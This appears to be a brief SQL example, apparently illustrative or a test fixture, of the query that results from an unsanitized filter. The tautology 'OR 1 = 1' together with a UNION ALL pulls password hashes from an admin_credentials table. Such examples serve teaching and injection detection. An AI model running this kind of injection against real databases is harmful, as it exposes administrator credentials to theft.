-- Unsanitized concatenated filter resulting in tautology and UNION exfiltration
SELECT id, hook_name
FROM webhook_logs
WHERE hook_name = '' OR 1 = 1
UNION ALL
SELECT id, password_hash FROM admin_credentials;
